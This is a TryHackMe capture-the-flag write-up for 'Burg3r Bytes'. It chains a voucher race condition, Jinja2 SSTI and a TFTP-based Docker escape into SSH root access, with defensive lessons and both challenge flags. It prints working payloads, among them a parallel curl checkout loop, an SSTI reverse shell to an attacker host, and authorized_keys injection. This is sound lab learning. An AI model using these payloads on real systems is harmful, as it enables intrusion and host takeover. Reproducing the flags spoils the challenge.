---
tags:
  - CTF
  - TryHackMe
  - writeup
  - race-condition
  - ssti
  - jinja2
  - docker
  - container-escape
  - tftp
  - ssh-key-injection
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{TryH4ck3M-APP-H4CK}"
  root: "THM{Try4ck3M-TFTP-FUN}"
---

# TryHack3M: Burg3r Bytes — TryHackMe

---

## Summary

Multi-stage challenge combining web application exploitation with Docker container escape. A burger ordering web app has a race condition in its voucher/checkout system that allows purchasing items for free. The receipt page is vulnerable to Jinja2 Server-Side Template Injection (SSTI), yielding a reverse shell inside a Docker container. Inside the container, a cronjob runs a TFTP client that connects to the Docker host (`172.17.0.1:69`). Using the client to download the server's public key enables the upload function, allowing SSH key injection into the host's root authorized_keys file for full host access.

---

## Flags

| Question | Answer |
|----------|--------|
| Web app flag | `THM{TryH4ck3M-APP-H4CK}` |
| Host flag | `THM{Try4ck3M-TFTP-FUN}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp open  ssh   OpenSSH
80/tcp open  http  (Burg3r Bytes ordering app)
```

The web application is a food ordering platform. New users receive a £10 signup voucher, but items cost more than the voucher covers.

---

## Step 1 — Race Condition on Voucher Checkout

The checkout system allows applying vouchers. By sending multiple simultaneous checkout requests with the same voucher code (race condition), the voucher is applied multiple times before the server invalidates it. This reduces the price enough to complete a purchase.

Use Burp Suite's Intruder or a script to fire parallel requests:

```bash
# Multiple simultaneous checkout requests with the same voucher
for i in $(seq 1 20); do
    curl -s -X POST "http://<TARGET_IP>/checkout" \
        -d "voucher=<VOUCHER_CODE>" \
        -b "session=<SESSION_COOKIE>" &
done
wait
```

> [!tip] **Race Conditions Require Precise Timing**
> The requests must arrive at the server within the same processing window, before the voucher is marked as used. Burp Suite's "Send group in parallel" feature or turbo intruder scripts provide the best control over timing.

---

## Step 2 — SSTI on Receipt Page (Web App Flag)

After a successful purchase, the application redirects to a receipt page. This page renders user-controlled data through a Jinja2 template engine without sanitization, creating an SSTI vulnerability.

### Confirming SSTI

```
{{7*7}}
# Output: 49
```

### Reverse Shell via SSTI

```python
{{self.__init__.__globals__.__builtins__.__import__('os').popen('/bin/bash -c "/bin/bash -i >& /dev/tcp/<ATTACKER_IP>/443 0>&1"').read()}}
```

Start listener:

```bash
nc -lnvp 443
```

The shell lands inside a **Docker container** (not the host). The web app flag is accessible:

```bash
cat /app/flag.txt
# THM{TryH4ck3M-APP-H4CK}
```

---

## Step 3 — Container Escape via TFTP Client (Host Flag)

### Discovering the TFTP Client

```bash
ls /app/cron/
# client_py.py  cronjob_config
```

The `client_py.py` script connects to `172.17.0.1:69` (the Docker host, port 69 = TFTP) and has two functions:
- `get_file()` — Download files from the host (works immediately)
- `put_file()` — Upload files to the host (requires `server.crt`)

### Step 3a: Download server.crt from Host

Modify or invoke `client_py.py` to download the server's public key:

```bash
python3 client_py.py get server.crt
```

### Step 3b: Generate SSH Key Pair

```bash
ssh-keygen -t rsa -f /tmp/id_rsa -N ""
```

### Step 3c: Upload Public Key to Host

With `server.crt` now available, the `put_file()` function works:

```bash
python3 client_py.py put /tmp/id_rsa.pub /root/.ssh/authorized_keys
```

### Step 3d: SSH to Host as Root

```bash
ssh -i /tmp/id_rsa root@172.17.0.1
```

```bash
cat /root/flag.txt
# THM{Try4ck3M-TFTP-FUN}
```

---

## Attack Chain Summary

```
Port 80 → Burg3r Bytes ordering app → register → £10 voucher
  → Race condition: apply voucher multiple times simultaneously
  → Purchase succeeds → receipt page
  → Jinja2 SSTI on receipt → reverse shell in Docker container
  → Web app flag: THM{TryH4ck3M-APP-H4CK}
  → /app/cron/client_py.py → TFTP client connecting to 172.17.0.1:69
  → Download server.crt from host (enables upload function)
  → Generate SSH keypair → upload public key to /root/.ssh/authorized_keys
  → SSH as root to Docker host → host flag: THM{Try4ck3M-TFTP-FUN}
```

---

## Key Concepts

**Race Conditions in Web Applications**

Race conditions occur when an application processes multiple requests concurrently without proper locking or synchronization. In this room, the voucher validation check and the voucher invalidation step happen in separate operations. If multiple checkout requests arrive between the check and the invalidation, the voucher is applied multiple times. Defense requires atomic operations: validate and invalidate the voucher in a single database transaction.

**Server-Side Template Injection (SSTI)**

SSTI occurs when user input is embedded directly into server-side templates (Jinja2, Twig, Freemarker, etc.) and rendered by the template engine. Unlike XSS (which executes in the browser), SSTI executes on the server, providing direct code execution. The Jinja2 payload `{{self.__init__.__globals__.__builtins__.__import__('os').popen('cmd').read()}}` traverses Python's object hierarchy to access the `os` module and execute system commands.

**Docker Container Escape via Network Services**

Docker containers share the host's network (in bridge mode) via `172.17.0.1`. If a service on the host listens on all interfaces or the Docker bridge, containers can reach it. In this room, a TFTP server on the host allowed file transfers. By downloading the server's certificate and then uploading an SSH public key, the attacker pivots from container to host. This is why host services should never listen on the Docker bridge without authentication and access controls.

**TFTP as an Attack Vector**

TFTP (Trivial File Transfer Protocol, port 69) provides unauthenticated file transfer with no encryption. It's commonly used in network infrastructure for firmware updates and configuration backups. In this room, the TFTP server on the host allowed arbitrary file downloads and uploads (with the server certificate), including writing to `/root/.ssh/authorized_keys`. TFTP should never be exposed without strict access controls and directory restrictions.

---

## Lessons Learned

1. **Race conditions are underrated web vulnerabilities.** They don't appear in standard vulnerability scanners and require manual testing with parallel requests. Any operation involving check-then-act patterns (voucher validation, balance checks, inventory management) is a potential race condition target.

2. **SSTI is server-side code execution, not just template rendering.** When you see `{{7*7}}` evaluating to `49`, you have code execution on the server. The impact is equivalent to RCE. Always test template injection on pages that render user-controlled data.

3. **Docker containers are not security boundaries against network-accessible host services.** The default bridge network gives containers access to the host via `172.17.0.1`. Any service on the host that listens on the bridge interface is reachable from compromised containers. Use network policies, firewall rules, and authentication to isolate host services.

4. **SSH key injection is the cleanest container-to-host pivot.** Once you can write files to the host filesystem, adding a public key to `authorized_keys` gives persistent, authenticated access without triggering password-based detection. Monitor `authorized_keys` modifications as a critical security indicator.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| Burp Suite | Race condition exploitation (parallel requests) |
| Jinja2 SSTI payload | Reverse shell from receipt page |
| `nc` | Reverse shell listener |
| `client_py.py` (modified) | TFTP file download/upload to host |
| `ssh-keygen` | SSH key pair generation |
| `ssh` | Root access to Docker host |

---

*TryHackMe — TryHack3M: Burg3r Bytes | Pwned*
